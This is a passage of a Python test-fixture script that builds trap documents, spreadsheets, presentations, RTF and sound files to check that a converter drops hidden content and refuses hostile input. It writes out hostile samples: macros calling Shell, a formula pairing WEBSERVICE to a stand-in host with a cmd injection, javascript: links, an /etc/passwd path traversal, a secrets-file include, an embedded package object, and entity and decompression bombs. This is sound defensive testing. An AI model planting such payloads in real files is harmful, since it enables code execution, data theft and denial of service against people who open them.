trap("what-was-deleted.odt", O.document(O.p('The offer is <text:change text:change-id="ct1"/>two million.'), changes=O.CHANGES.replace("SECRET-DELETED words that were taken out.", "one million")),
     "A document with changes tracked. The figure that was deleted is kept in a list of changes beside the text, and is not carried across.",
     "odt", node="succeeds", group=G, absent="one million")
trap("comment-and-hidden-words.odt", O.document(O.p("Minutes of the meeting." + O.span(" Do not circulate the paragraph about pay.", "T4") + '<office:annotation><text:p>Check the redundancy figures</text:p></office:annotation>')),
     "A document with hidden words and a comment beside the text. Neither is carried across.",
     "odt", node="succeeds", group=G, absent="circulate")
trap("hidden-section.odt", O.document(O.p("Shown.") + '<text:section text:name="Draft" text:display="none">%s</text:section>' % O.p("The draft settlement terms.") + '<text:section text:name="Maybe" text:display="condition" text:condition="ooow:1">%s</text:section>' % O.p("The draft settlement terms again.")),
     "A section hidden outright, and one shown only on a condition the document sets. Neither is carried across.",
     "odt", node="succeeds", group=G, absent="settlement")
trap("hidden-paragraph.odt", O.document(O.p("Shown.") + O.p('<text:hidden-paragraph text:condition="ooow:1" text:is-hidden="true"/>The redundancy list.')),
     "A paragraph hidden by a condition. It is not carried across.",
     "odt", node="succeeds", group=G, absent="redundancy")
trap("hidden-paragraph-in-a-box.odt", O.document(O.p("Shown.") + O.p('<draw:frame draw:name="Box"><draw:text-box>%s%s</draw:text-box></draw:frame>' % (O.p("The pay figures.", "P1"), O.p('<text:hidden-paragraph text:is-hidden="true"/>The pay figures again.')))),
     "A box of text with two paragraphs in it, one hidden by its style and one by a mark. A box is read as the page is, and neither is carried across.",
     "odt", node="succeeds", group=G, absent="pay figures")
trap("hidden-field.odt", O.document(O.p('Total: <text:variable-set text:name="v" text:display="none">the figure before the audit</text:variable-set>shown.')),
     "A field whose value is set where it is not shown. It is not carried across.",
     "odt", node="succeeds", group=G, absent="before the audit")
trap("hidden-column.odt", O.document('<table:table table:name="T"><table:table-column/><table:table-column table:visibility="collapse"/><table:table-row><table:table-cell>%s</table:table-cell><table:table-cell>%s</table:table-cell></table:table-row></table:table>' % (O.p("Name"), O.p("Salary withheld"))),
     "A table with a column folded away, as a spreadsheet hides one. The column is not carried across.",
     "odt", node="succeeds", group=G, absent="withheld")
trap("hidden-under-another-name.odt", O.document(O.p("Shown.") + '<text:section text:name="S" text:display="none" foo:display="true" xmlns:foo="urn:example:foo">%s</text:section>' % O.p("The draft terms.")
                                                 + O.p(O.span("And these.", "Z")), automatic=O.AUTOMATIC + '<style:style style:name="Z" style:family="text"><foo:text-properties xmlns:foo="urn:example:foo"/><style:text-properties text:display="none"/></style:style>'),
     "A hidden section that also says, in a vocabulary of its own, that it is shown; and a hidden style with an empty part of another vocabulary before the part that hides. OpenDocument's own words decide; the others are not taken for them.",
     "odt", node="succeeds", group=G, absent="draft terms")
trap("link-that-is-code.odt", O.document(O.p("Please " + O.link("read the report", "javascript:" + MARK) + " today.")),
     "A link whose address is a line of code. The words of the link are kept; the address is not.",
     "odt", node="succeeds", group=G, absent="javascript:")
trap("fetches-a-picture.odt", O.document(O.p(O.picture("http://canary.invalid/tracking.png", "A chart of the year"))),
     "A picture kept on another site, fetched whenever the document is opened, which tells that site who opened it and when. It is not fetched; its description is kept.",
     "odt", node="succeeds", group=G, absent="canary.invalid")
trap("picture-that-is-a-script.odt", O.document(O.p(O.picture("Pictures/chart.png", "A chart of the year")), pictures={"Pictures/chart.png": b"<script>" + MARK.encode() + b"</script>"}),
     "A part named as a PNG that is a script. A picture is believed by its bytes, not its name: it is not put on the page, and its description is.",
     "odt", node="succeeds", group=G)
trap("picture-outside-the-document.odt", O.document(O.p(O.picture("../../../etc/passwd", "A chart of the year"))),
     "A picture that says it is a file outside the document. It is not read; its description is kept.",
     "odt", node="succeeds", group=G, absent="passwd")
trap("macro-in-an-open-document.odt", O.document(ODT_PLAIN + '<text:p><text:script script:language="ooo:Basic" xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0">Shell("' + SHELL + '")</text:script></text:p>', extra={"Basic/Standard/Module1.xml": b'<script:module script:name="Module1">Sub Main: Shell("' + SHELL.encode() + b'"): End Sub</script:module>'}),
     "An open document with a macro in it and a script in its text. Neither is run nor carried anywhere.",
     "odt", node="succeeds", group=G, absent="Shell")
trap("spreadsheet-named-as-text.odt", O.document(ODT_PLAIN, mimetype="application/vnd.oasis.opendocument.spreadsheet"),
     "A file that says, in the first thing it holds, that it is an OpenDocument spreadsheet, with the name of a text document, and that holds text and no sheets. It is not taken for text, and is refused as a spreadsheet with nothing in it.",
     "ods", node="fails", mismatch=True, note="This file is not a valid ODS spreadsheet", group="identity")
trap("open-document-named-as-word.docx", ODT,
     "An OpenDocument text with the name of a Word document. It is read as what it is.",
     "odt", node="succeeds", mismatch=True, group="identity")

# --- OpenDocument spreadsheets: ODS -----------------------------------------------------------------
# The same ZIP of XML, and a sheet that can say a cell or a row is repeated a million times. An
# empty one repeated to the edge of the sheet is how every sheet ends, and costs nothing; a full
# one is counted against the limits as if it had been written out.
import ods as S2  # noqa: E402

G = "workbooks"
ODS = read("ods", "sample.ods")
NOT_ODS = "This file is not a valid ODS spreadsheet"
BOOK_TOO_LARGE = "This workbook is too large to convert in a browser"
ODS_PLAIN = [S2.sheet("Sheet1", [S2.row(S2.text("name"), S2.text("value")), S2.row(S2.text("a"), S2.number(1))])]

trap("truncated.ods", ODS[: len(ODS) // 2],
     "An OpenDocument spreadsheet cut off half-way. Its type is still at the front, and it is refused as a damaged spreadsheet.",
     "ods", node="fails", note=NOT_ODS, group=G)
trap("locked-with-a-password.ods", S2.workbook(ODS_PLAIN, encrypted=True),
     "An OpenDocument spreadsheet saved with a password. Its parts are scrambled, and are not guessed at.",
     "ods", node="fails", note="This workbook is locked with a password, and cannot be read without it", group=G)
trap("entity-bomb.ods", S2.workbook(ODS_PLAIN, prolog=BOMB),
     'The "billion laughs" in an open spreadsheet.',
     "ods", node="fails", note=NOT_ODS, group=G)
trap("bomb-inside.ods", S2.workbook([S2.sheet("Sheet1", [S2.row(S2.text("x")) + " " * (300 * 1024 * 1024)])]),
     "An open spreadsheet whose sheets are three hundred megabytes of spaces, packed small.",
     "ods", node="fails", note=BOOK_TOO_LARGE, group=G)
trap("a-row-a-million-times.ods", S2.workbook([S2.sheet("Sheet1", ['<table:table-row table:number-rows-repeated="1048576">%s</table:table-row>' % "".join(S2.text("x") for _ in range(8))])]),
     "One row of eight cells, said to be repeated a million times: eight million cells from a file of a few hundred bytes. It is counted before any is set aside.",
     "ods", node="fails", note=BOOK_TOO_LARGE, group=G)
trap("a-cell-across-two-million-columns.ods", S2.workbook([S2.sheet("Sheet1", ['<table:table-row><table:table-cell table:number-columns-repeated="2000000" office:value-type="string"><text:p>x</text:p></table:table-cell></table:table-row>'])]),
     "One cell said to be repeated across two million columns, more than any sheet has.",
     "ods", node="fails", note=BOOK_TOO_LARGE, group=G)
trap("row-groups-two-hundred-deep.ods", S2.workbook([S2.sheet("Sheet1", ["<table:table-row-group>" * 200 + S2.row(S2.text("deep")) + "</table:table-row-group>" * 200])]),
     "A group of rows inside a group of rows, two hundred times over.",
     "ods", node="fails", note=NOT_ODS, group=G)
trap("comment-on-a-cell.ods", S2.workbook([S2.sheet("Sheet1", [S2.row(S2.text("name"), S2.text("pay")), S2.row(S2.text("Ada"), '<table:table-cell office:value-type="float" office:value="1"><text:p>1</text:p><office:annotation><text:p>Check before the review: overpaid</text:p></office:annotation></table:table-cell>')])]),
     "A comment on a cell, which a spreadsheet shows only when asked. It is not the cell, and is not carried across.",
     "ods", node="succeeds", group=G, absent="overpaid")
trap("formula-that-runs-a-program.ods", S2.workbook([S2.sheet("Sheet1", [S2.row(S2.text("total")), S2.row('<table:table-cell table:formula="of:=WEBSERVICE(&quot;http://canary.invalid/&quot;)&amp;cmd|&apos; /C %s&apos;!A0" office:value-type="float" office:value="7"><text:p>7</text:p></table:table-cell>' % SHELL)])]),
     "A formula that asks for a page from another site and to run a command. Formulas are never worked out: the value it last showed is the value.",
     "ods", node="succeeds", group=G, absent="canary.invalid")
trap("hidden-sheet-under-another-name.ods", S2.workbook([S2.sheet("Shown", [S2.row(S2.text("a")), S2.row(S2.text("b"))]), S2.sheet("Payroll", [S2.row(S2.text("name")), S2.row(S2.text("the salaries"))], hidden=True)],
                                                   styles=S2.STYLES.replace('<style:table-properties table:display="false"/>', '<style:table-properties table:display="false" foo:display="true" xmlns:foo="urn:example:foo"/>')),
     "A hidden sheet whose style also says, in a vocabulary of its own, that it is shown. OpenDocument's own words decide.",
     "ods", node="succeeds", group=G, absent="salaries")
trap("macro-in-an-open-spreadsheet.ods", S2.workbook(ODS_PLAIN, extra={"Basic/Standard/Module1.xml": b'<script:module script:name="Module1">Sub Main: Shell("' + SHELL.encode() + b'"): End Sub</script:module>'}),
     "An open spreadsheet with a macro in it. It is neither run nor carried anywhere.",
     "ods", node="succeeds", group=G, absent="Shell")
LONG_NAME = "<text:s text:c=\"100\"/>" * 9990 + "x"
trap("a-long-name-for-every-column.ods", S2.workbook([S2.sheet("Sheet1", [
        '<table:table-row><table:table-cell table:number-columns-repeated="16384" office:value-type="string"><text:p>%s</text:p></table:table-cell></table:table-row>' % LONG_NAME,
        S2.row(S2.number(1))])]),
     "A first row of sixteen thousand cells, each a million letters long, in a file of a few kilobytes. Each cell names a column, and a name was once made for each by copying the million letters: sixteen gigabytes. A name is kept to a length a name has.",
     "ods", node="succeeds", group=G)
trap("shorthand-after-a-long-comment.ods", S2.workbook(ODS_PLAIN, prolog="<!--" + "x" * 5000 + '-->' + '<!DOCTYPE office:document-content [<!ENTITY s "words from nowhere">]>'),
     "A spreadsheet whose text part declares shorthand of its own after a comment five thousand letters long, past where the first check looked. Office files never declare any, and the whole part is looked at.",
     "ods", node="fails", note=NOT_ODS, group=G)
trap("repeated-one-and-a-half-times.ods", S2.workbook([S2.sheet("Sheet1", [S2.row(S2.text("a"), S2.text("b")), '<table:table-row><table:table-cell table:number-columns-repeated="1.5" office:value-type="float" office:value="1"><text:p>1</text:p></table:table-cell>%s</table:table-row>' % S2.number(2)])]),
     "A cell said to be repeated one and a half times. A count is a whole number; one that is not would put the cells after it nowhere.",
     "ods", node="fails", note=NOT_ODS, group=G)
trap("sheet-hidden-by-the-style-it-is-based-on.ods", S2.workbook([S2.sheet("Shown", [S2.row(S2.text("a")), S2.row(S2.text("b"))]), '<table:table table:name="Payroll" table:style-name="child">%s</table:table>' % "".join([S2.row(S2.text("name")), S2.row(S2.text("the salaries"))])],
                                                                styles=S2.STYLES + '<style:style style:name="child" style:family="table" style:parent-style-name="ta2"/>'),
     "A sheet whose own style says nothing of being shown, and is based on a style that hides it. It is hidden.",
     "ods", node="succeeds", group=G, absent="salaries")
def column_letters(n):
    out = ""
    n += 1
    while n:
        n, r = divmod(n - 1, 26)
        out = chr(65 + r) + out
    return out


trap("a-long-name-for-every-column.xlsx", book({
        "xl/sharedStrings.xml": ('<?xml version="1.0"?><sst xmlns="%s" count="1" uniqueCount="1"><si><t>%s</t></si></sst>' % (SHEET_NS, "x" * 1_000_000)).encode(),
        "xl/worksheets/sheet2.xml": sheet('<row r="1">%s</row><row r="2"><c r="A2"><v>1</v></c></row>' % "".join('<c r="%s1" t="s"><v>0</v></c>' % column_letters(i) for i in range(16384)))}),
     "A first row of sixteen thousand cells that all show one text a million letters long. Each cell names a column, and a name was once made for each by copying the million letters. A name is kept to a length a name has.",
     "xlsx", node="succeeds", group=G)
trap("shorthand-after-a-long-comment.xlsx", book({"xl/worksheets/sheet2.xml": sheet('<row r="1"><c r="A1" t="inlineStr"><is><t>a</t></is></c></row>', before="<!--" + "x" * 5000 + '--><!DOCTYPE worksheet [<!ENTITY s "words from nowhere">]>')}),
     "A workbook whose sheet declares shorthand of its own after a comment five thousand letters long, past where the check once looked.",
     "xlsx", node="fails", note="This file is not a valid XLSX workbook", group=G)
trap("times-spaces-and-text-results.ods", S2.workbook([S2.sheet("Sheet1", [
        S2.row(S2.text("late"), S2.text("words"), S2.text("result")),
        S2.row('<table:table-cell office:value-type="time" office:time-value="-PT01H30M00S"><text:p>-01:30:00</text:p></table:table-cell>',
               '<table:table-cell office:value-type="string"><text:p>  two <text:span> words </text:span> </text:p><text:p>  and<text:s text:c="2"/>more</text:p></table:table-cell>',
               '<table:table-cell table:formula="of:=&quot;a&quot;&amp;&quot;b&quot;" office:value-type="string" office:string-value="ab"><text:p>ab</text:p></table:table-cell>')])]),
     "A time before zero, text whose spaces fall between its runs and at the ends of its paragraphs, and a formula whose result is text. The time keeps its sign; spaces are one space, as the standard says, except those marked as spaces; a text result is the value.",
     "ods", node="succeeds", group="unusual")
trap("open-spreadsheet-named-as-excel.xlsx", ODS,
     "An OpenDocument spreadsheet with the name of an Excel workbook. It is read as what it is.",
     "ods", node="succeeds", mismatch=True, group="identity")

# --- OpenDocument presentations: ODP -----------------------------------------------------------------
# Slides of boxes, each box read as an ODT's text is. What a presenter keeps from the audience
# sits beside the slides: notes, hidden slides, shapes not shown, placeholders never filled in.
import odp as P2  # noqa: E402

G = "slides"
ODP = read("odp", "sample.odp")
NOT_ODP = "This file is not a valid ODP presentation"
ODP_PLAIN = [P2.page("One", [P2.box(O.p("A title"), "title"), P2.box(O.p("One slide of an open presentation."), "outline")])]

trap("truncated.odp", ODP[: len(ODP) // 2],
     "An OpenDocument presentation cut off half-way. Its type is still at the front, and it is refused as a damaged presentation.",
     "odp", node="fails", note=NOT_ODP, group=G)
trap("locked-with-a-password.odp", P2.presentation(ODP_PLAIN, encrypted=True),
     "An open presentation saved with a password. Its parts are scrambled, and are not guessed at.",
     "odp", node="fails", note="This presentation is locked with a password, and cannot be read without it", group=G)
trap("entity-bomb.odp", P2.presentation(ODP_PLAIN, prolog=BOMB),
     'The "billion laughs" in an open presentation.',
     "odp", node="fails", note=NOT_ODP, group=G)
trap("shorthand-after-a-long-comment.odp", P2.presentation(ODP_PLAIN, prolog="<!--" + "x" * 5000 + '--><!DOCTYPE office:document-content [<!ENTITY s "words from nowhere">]>'),
     "A presentation that declares shorthand of its own after a comment five thousand letters long.",
     "odp", node="fails", note=NOT_ODP, group=G)
trap("groups-two-hundred-deep.odp", P2.presentation([P2.page("One", [P2.box(O.p("Groups"), "title"), "<draw:g>" * 200 + P2.box(O.p("deep")) + "</draw:g>" * 200])]),
     "A group of shapes inside a group of shapes, two hundred times over.",
     "odp", node="fails", note=NOT_ODP, group=G)
trap("every-slide-hidden.odp", P2.presentation([P2.page("One", [P2.box(O.p("A title"), "title")], hidden=True), P2.page("Two", [P2.box(O.p("Another"), "title")], hidden=True)]),
     "A presentation whose every slide is marked not to be shown. There is nothing to convert.",
     "odp", node="fails", note="This presentation has no text in it to convert", group=G)
trap("hidden-slide.odp", P2.presentation(ODP_PLAIN + [P2.page("Two", [P2.box(O.p("Not for the board"), "title"), P2.box(O.p("The figures from before the audit."), "outline")], hidden=True)]),
     "A presentation with a slide marked not to be shown. It is not carried across.",
     "odp", node="succeeds", group=G, absent="before the audit")
trap("speaker-notes.odp", P2.presentation([P2.page("One", [P2.box(O.p("A title"), "title")], notes="Do not mention the layoffs until asked.")]),
     "A presentation with speaker notes, which the presenter reads and the audience does not. They are not carried across.",
     "odp", node="succeeds", group=G, absent="layoffs")
trap("shapes-not-shown.odp", P2.presentation([P2.page("One", [P2.box(O.p("A title"), "title"), P2.box(O.p("Draft figure, unchecked"), display="none"), P2.box(O.p("For the printed copy only: unchecked"), display="printer"),
                                                             '<draw:g draw:display="none">%s</draw:g>' % P2.box(O.p("A group hidden whole: unchecked"))])]),
     "A slide with a box hidden outright, one shown only when printed, and a group hidden whole. None is on the slide the audience saw, and none is carried across.",
     "odp", node="succeeds", group=G, absent="unchecked")
trap("placeholder-never-filled-in.odp", P2.presentation([P2.page("One", [P2.box(O.p("A title"), "title"), P2.box(O.p("Click to add Text"), "outline", placeholder=True)])]),
     "A slide with a placeholder that was never filled in, showing its prompt. The prompt is the program's words, not the presentation's.",
     "odp", node="succeeds", group=G, absent="Click to add")
HIDDEN_ELSEWHERE = P2.DEFAULTS.replace("</office:styles>", '<style:style style:name="Concealed" style:family="drawing-page"><style:drawing-page-properties presentation:visibility="hidden"/></style:style></office:styles>')
trap("slide-hidden-by-a-style-kept-elsewhere.odp", P2.presentation(ODP_PLAIN + [
        '<draw:page draw:name="Two" draw:style-name="Concealed">%s</draw:page>' % P2.box(O.p("The figures from before the audit."), "title"),
        '<draw:page draw:name="Three" draw:style-name="child">%s</draw:page>' % P2.box(O.p("The figures from before the audit, again."), "title")],
        defaults=HIDDEN_ELSEWHERE, styles=P2.STYLES + '<style:style style:name="child" style:family="drawing-page" style:parent-style-name="Concealed"/>'),
     "Two hidden slides: one whose style, kept with the named styles and not beside the slides, hides it, and one whose style says nothing and is based on that one. Neither is carried across.",
     "odp", node="succeeds", group=G, absent="before the audit")
trap("shape-on-a-hidden-layer.odp", P2.presentation([P2.page("One", [P2.box(O.p("A title"), "title"), P2.box(O.p("Draft figure, unchecked")).replace("<draw:frame ", '<draw:frame draw:layer="drafts" ', 1)])],
                                                    masters='<office:master-styles><draw:layer-set><draw:layer draw:name="layout"/><draw:layer draw:name="drafts" draw:display="none"/></draw:layer-set></office:master-styles>'),
     "A box on a layer the presentation does not show. It is not on the slide the audience saw, and is not carried across.",
     "odp", node="succeeds", group=G, absent="unchecked")
trap("hidden-in-one-vocabulary-shown-in-another.odp", P2.presentation([P2.page("One", [P2.box(O.p("A title"), "title"), P2.box(O.p("Draft figure, unchecked")).replace("<draw:frame ", '<draw:frame draw:display="none" text:display="always" ', 1)]),
                                                                     '<draw:page draw:name="Two" draw:style-name="dp2" presentation:style-name="dp1">%s</draw:page>' % P2.box(O.p("A hidden slide, unchecked"), "title")]),
     "A box hidden by drawing's own word and shown by another vocabulary's word of the same name, and a hidden slide given a shown style by another vocabulary. Each word is read in the vocabulary it belongs to: both are hidden.",
     "odp", node="succeeds", group=G, absent="unchecked")
trap("notes-and-hidden-frames-inside-text.odp", P2.presentation([P2.page("One", [P2.box(O.p("A title"), "title"),
        P2.box(O.p("Shown.<presentation:notes><draw:frame><draw:text-box>%s</draw:text-box></draw:frame></presentation:notes>" % O.p("Unchecked notes")) + P2.box(O.p("A printed copy, unchecked"), display="printer") + P2.box(O.p("7, unchecked"), "page-number")),
        P2.box(O.p('<text:hidden-paragraph text:is-hidden="true"/>A hidden line, unchecked'), "title")])]),
     "Speaker notes put inside a paragraph, a box shown only in print and a slide number inside a box of text, and a second title that is hidden. None is carried across.",
     "odp", node="succeeds", group=G, absent="unchecked")
trap("shape-made-a-link.odp", P2.presentation([P2.page("One", [P2.box(O.p("A title"), "title"), '<draw:a xlink:href="https://omsett.com/">%s</draw:a>' % P2.box(O.p("A box that is a link"))])]),
     "A box of text made into a link, so that clicking it opens a page. Its words are on the slide, and are kept.",
     "odp", node="succeeds", group="unusual")
trap("link-that-is-code.odp", P2.presentation([P2.page("One", [P2.box(O.p("Links"), "title"), P2.box(O.p("Please " + O.link("read the report", "javascript:" + MARK) + " today."))])]),
     "A link whose address is a line of code. The words of the link are kept; the address is not.",
     "odp", node="succeeds", group=G, absent="javascript:")
trap("picture-that-is-a-script.odp", P2.presentation([P2.page("One", [P2.box(O.p("A chart"), "title"), '<draw:frame><draw:image xlink:href="Pictures/chart.png"/><svg:desc>A chart of the year</svg:desc></draw:frame>'])], pictures={"Pictures/chart.png": b"<script>" + MARK.encode() + b"</script>"}),
     "A part named as a PNG that is a script. It is not put on the page; its description is.",
     "odp", node="succeeds", group=G)
trap("fetches-a-picture.odp", P2.presentation([P2.page("One", [P2.box(O.p("A chart"), "title"), '<draw:frame><draw:image xlink:href="http://canary.invalid/tracking.png"/><svg:desc>A chart of the year</svg:desc></draw:frame>'])]),
     "A picture kept on another site, fetched whenever the presentation is shown. It is not fetched; its description is kept.",
     "odp", node="succeeds", group=G, absent="canary.invalid")
trap("macro-in-an-open-presentation.odp", P2.presentation(ODP_PLAIN, extra={"Basic/Standard/Module1.xml": b'<script:module script:name="Module1">Sub Main: Shell("' + SHELL.encode() + b'"): End Sub</script:module>'}),
     "An open presentation with a macro in it. It is neither run nor carried anywhere.",
     "odp", node="succeeds", group=G, absent="Shell")
trap("open-presentation-named-as-powerpoint.pptx", ODP,
     "An OpenDocument presentation with the name of a PowerPoint file. It is read as what it is.",
     "odp", node="succeeds", mismatch=True, group="identity")

# --- RTF and plain text -----------------------------------------------------------------------------
# RTF is text in braces, read by Pandoc after Omsett's own walk of it. Its words can be marked
# deleted, hidden, a comment, or an instruction, and a field can name a file on the computer.
# Its groups can nest without end, and a run of raw bytes can say it is longer than the file.
import rtf as RT  # noqa: E402

G = "documents"
RTF = read("rtf", "sample.rtf")
NOT_RTF = "This file is not a valid RTF document"


def rtf_doc(*paragraphs, **more):
    return RT.document("".join(RT.para(p) for p in paragraphs), **more)


trap("truncated.rtf", RTF[: len(RTF) // 2],
     "An RTF document cut off half-way, before the brace that closes it. It is refused as damaged, not read as far as it goes.",
     "rtf", node="fails", note=NOT_RTF, group=G)
trap("groups-three-hundred-deep.rtf", RT.document("{" * 300 + "deep" + "}" * 300),
     "A group inside a group, three hundred times over. Two hundred is deeper than any document nests.",
     "rtf", node="fails", note=NOT_RTF, group=G)
trap("raw-bytes-past-the-end.rtf", rtf_doc("{\\bin2000000000 x}"),
     "A run of raw bytes that says it is two billion bytes long, in a file of a few hundred.",
     "rtf", node="fails", note=NOT_RTF, group=G)
trap("words-after-the-end.rtf", RT.document(RT.para("Words.") + "}}"),
     "A document that closes its last brace early and goes on after it. What follows the end would be read by one program and not another; the document is refused, not read as far as its end.",
     "rtf", node="fails", note=NOT_RTF, group=G)
trap("what-was-deleted.rtf", rtf_doc("The offer is {\\deleted one million }two million.", "Then \\deleted cut \\u233? words \\deleted0 back."),
     "A document with changes tracked. The figures and words that were deleted are still in the file, marked so, and are not carried across.",
     "rtf", node="succeeds", group=G, absent="one million")
trap("hidden-and-commented.rtf", rtf_doc("Minutes of the meeting.{\\v  Do not circulate the paragraph about pay.}{\\*\\annotation{\\*\\atnid X}Check the redundancy figures}"),
     "Hidden words, and a comment beside the text. Neither is carried across.",
     "rtf", node="succeeds", group=G, absent="circulate")
trap("field-that-includes-a-file.rtf", rtf_doc('{\\field{\\*\\fldinst INCLUDETEXT "C:\\\\\\\\Users\\\\\\\\secrets.txt"}{\\fldrslt Report.}}', '{\\field{\\*\\fldinst INCLUDEPICTURE "http://canary.invalid/x.png"}{\\fldrslt }}'),
     "A field that tells a word processor to put a file from the computer into the document, and one that fetches a picture from another site. What the first last showed is kept; neither is followed.",
     "rtf", node="succeeds", group=G, absent="canary.invalid")
trap("link-that-is-code.rtf", rtf_doc("Please " + '{\\field{\\*\\fldinst{HYPERLINK "javascript:' + MARK + '"}}{\\fldrslt read the report}}' + " today."),
     "A link whose address is a line of code. The words of the link are kept; the address is not.",
     "rtf", node="succeeds", group=G, absent="javascript:")
trap("embedded-object.rtf", rtf_doc("Before.", "{\\object\\objemb{\\*\\objclass Package}{\\*\\objdata 0105000002000000" + SHELL.encode().hex() + "}}", "After."),
     "A program packed inside the document as an embedded object, as such files were used to attack people. It is neither run nor carried anywhere.",
     "rtf", node="succeeds", group=G)
trap("picture-that-is-a-script.rtf", rtf_doc("A chart: {\\pict\\pngblip\\picw10\\pich10 " + (b"<script>" + MARK.encode() + b"</script>").hex() + "}"),
     "A picture that says it is a PNG and is a script. It is not put on the page.",
     "rtf", node="succeeds", group=G)
trap("the-author.rtf", RT.document(RT.para("A short note."), title="Note", author="Ada Lovelace, the author"),
     "A document whose information block names its author and the last person to save it. Neither is carried across.",
     "rtf", node="succeeds", group=G, absent="Lovelace")
trap("document-named-as-rtf.rtf", read("docx", "sample.docx"),
     "A Word document with the name of an RTF document. It is read as what it is.",
     "docx", node="succeeds", mismatch=True, group="identity")
trap("text-named-as-rtf.rtf", b"Just a few words, with no braces at all.\n",
     "Plain text with the name of an RTF document. It is not RTF, and is not taken for it.",
     "unknown", group="identity")

G = "text"
trap("picture-named-as-text.txt", GOOD,
     "A PNG with the name of a text file. A name never makes text of something that is not.",
     "png", node="succeeds", mismatch=True, group="identity")
trap("not-utf8.txt", "Caf\u00e9 au lait, in the encoding Windows once used.\n".encode("cp1252"),
     "Text in an older encoding than UTF-8. It is not read as text, as it cannot be read correctly.",
     "unknown", group="identity")

# --- the long tail of sound: M4A, AAC, AC-3, WMA, Ogg, Opus, WavPack, TTA ----------------------------
# Read by FFmpeg (libav.js), which forgives: it is told to stop at damage, and Omsett refuses a
# file that holds less than it says. What cannot be checked is said: AAC, WMA and Opus carry no
# checksum over their sound, so damage inside them is played, as any player plays it.
import subprocess as _subprocess  # noqa: E402
import tempfile as _tempfile  # noqa: E402


def ffmpeg_made(ext, *args):
    """A file made by ffmpeg from the WAV sample, with these arguments. Needs ffmpeg, as make-samples.sh does."""
    with _tempfile.TemporaryDirectory() as folder:
        out = os.path.join(folder, "made." + ext)
        _subprocess.run(["ffmpeg", "-hide_banner", "-loglevel", "error", "-y", *args, "-fflags", "+bitexact", out], check=True)
        with open(out, "rb") as f:
            return f.read()


G = "sound"
SOUND_WAV = os.path.join(FIXTURES, "wav", "sample.wav")
LONG = {"m4a": read("m4a", "sample.m4a"), "wma": read("wma", "sample.wma"), "ogg": read("ogg", "sample.ogg"), "opus": read("opus", "sample.opus"),
        "wv": read("wv", "sample.wv"), "tta": read("tta", "sample.tta"), "aac": read("aac", "sample.aac"), "ac3": read("ac3", "sample.ac3")}
DAMAGED = "This sound file is damaged: part of it could not be read"
# Each is refused where the cut is first noticed: a container that names a part past the end is
# not a valid file; a stream cut inside a stretch is damaged; Ogg, walked page by page, and AC-3,
# which has no container, are short.
CUT_NOTES = {"m4a": "This file is not a valid M4A file", "ogg": "This sound file holds less sound than it says. It may have been cut short",
             "opus": "This sound file holds less sound than it says. It may have been cut short",
             "wv": "This WavPack file has no sound in it", "ac3": "This sound file holds less sound than it says. It may have been cut short",
             "aac": DAMAGED, "wma": DAMAGED, "tta": DAMAGED}
for ext, data in LONG.items():
    # Cut through the middle of a frame, not on the edge of one.
    trap("truncated." + ext, data[: len(data) // 2 + 101],
         "A sound file cut off part-way, through the middle of a stretch of sound. It is refused, not handed back short.",
         ext, node="fails", note=CUT_NOTES[ext], group=G)
for ext in ["m4a", "wv", "tta", "ac3"]:
    damaged = bytearray(LONG[ext])
    for i in range(len(damaged) // 2, len(damaged) // 2 + 64):
        damaged[i] ^= 0x5A
    trap("damaged-in-the-middle." + ext, bytes(damaged),
         "A sound file with sixty-four bytes in the middle of its sound changed. Its own checks catch it, and it is refused, not played as noise.",
         ext, node="fails", note=DAMAGED, group=G)
# Ogg is walked by Omsett before FFmpeg reads it: FFmpeg plays a page whose checksum fails, and
# reads a file cut between two pages as a shorter whole one.
for ext in ["ogg", "opus"]:
    data = LONG[ext]
    damaged = bytearray(data)
    damaged[len(data) - 5] ^= 0x01
    trap("damaged-in-the-middle." + ext, bytes(damaged),
         "An Ogg file with one byte of its sound changed. The page's own checksum no longer matches, and it is refused, not played.",
         ext, node="fails", note=DAMAGED, group=G)
    trap("cut-between-pages." + ext, data[: data.rfind(b"OggS")],
         "An Ogg file cut exactly between two pages, so that every page left is whole. Its end was never marked, and it is refused as cut short.",
         ext, node="fails", note="This sound file holds less sound than it says. It may have been cut short", group=G)
TRACKS = "This file holds more than one track. Omsett converts a file with one track of sound"
trap("two-tracks.m4a", ffmpeg_made("m4a", "-i", SOUND_WAV, "-i", SOUND_WAV, "-map", "0:a", "-map", "1:a", "-c:a", "alac"),
     "An M4A with two tracks of sound. Converting the first would drop the second without a word, so it is refused.",
     "m4a", node="fails", note=TRACKS, group=G)
trap("film-named-as-sound.m4a", ffmpeg_made("m4a", "-f", "lavfi", "-i", "testsrc=size=64x48:rate=5:duration=1", "-i", SOUND_WAV, "-shortest", "-c:v", "mpeg4", "-c:a", "alac"),
     "A film in an MPEG-4 container with the name of a sound file. Its own label says it is a film, and it is known as one, not as sound.",
     "unregistered", mismatch=True, group="identity")
trap("film-named-as-sound.wma", ffmpeg_made("wma", "-f", "lavfi", "-i", "testsrc=size=64x48:rate=5:duration=1", "-i", SOUND_WAV, "-shortest", "-c:v", "wmv2", "-c:a", "wmav2"),
     "A film in Windows Media's container with the name of a sound file. It is not a sound file, and is refused as a film.",
     "wma", node="fails", note="This file holds a film, not only sound. Omsett converts sound files", group="identity")
trap("six-channels.ac3", ffmpeg_made("ac3", "-f", "lavfi", "-i", "sine=frequency=440:duration=0.5:sample_rate=48000", "-af", "pan=5.1|c0=c0|c1=c0|c2=c0|c3=c0|c4=c0|c5=c0", "-c:a", "ac3"),
     "Dolby Digital in six channels, as a film's sound is. Every channel is kept where the format can hold it.",
     "ac3", node="succeeds", group="unusual")
trap("sound-named-as-video.m4a", LONG["opus"],
     "An Opus file with an M4A's name. It is read as what it is.",
     "opus", node="succeeds", mismatch=True, group="identity")

# --- a PDF taken apart (split, or a range of its pages) --------------------------------------------
# qpdf copies pages as they are, so what it would copy with them is decided first. Converted to
# PDF, which is a split.
THREE = read("pdf", "three-pages.pdf")
trap("layers-kept-hidden.pdf", THREE,
     "A PDF with a layer it keeps hidden. Splitting would copy the layer with its page, where any reader can turn it on, so it is not split.",
     "pdf", node="fails", to="pdf", group="documents",
     note="This PDF has layers, which can keep parts of a page hidden. Splitting copies pages as they are, hidden parts and all, so it is not split. Make pictures of its pages instead, which leaves hidden layers out")
FULL = read("pdf", "full-of-things.pdf")
redact = FULL.replace(b"/Subtype /Popup /Rect [420 600 560 700]", b"/Subtype /Redact /Rect [420 600 560 70]")
assert len(redact) == len(FULL)
trap("redaction-not-applied.pdf", redact,
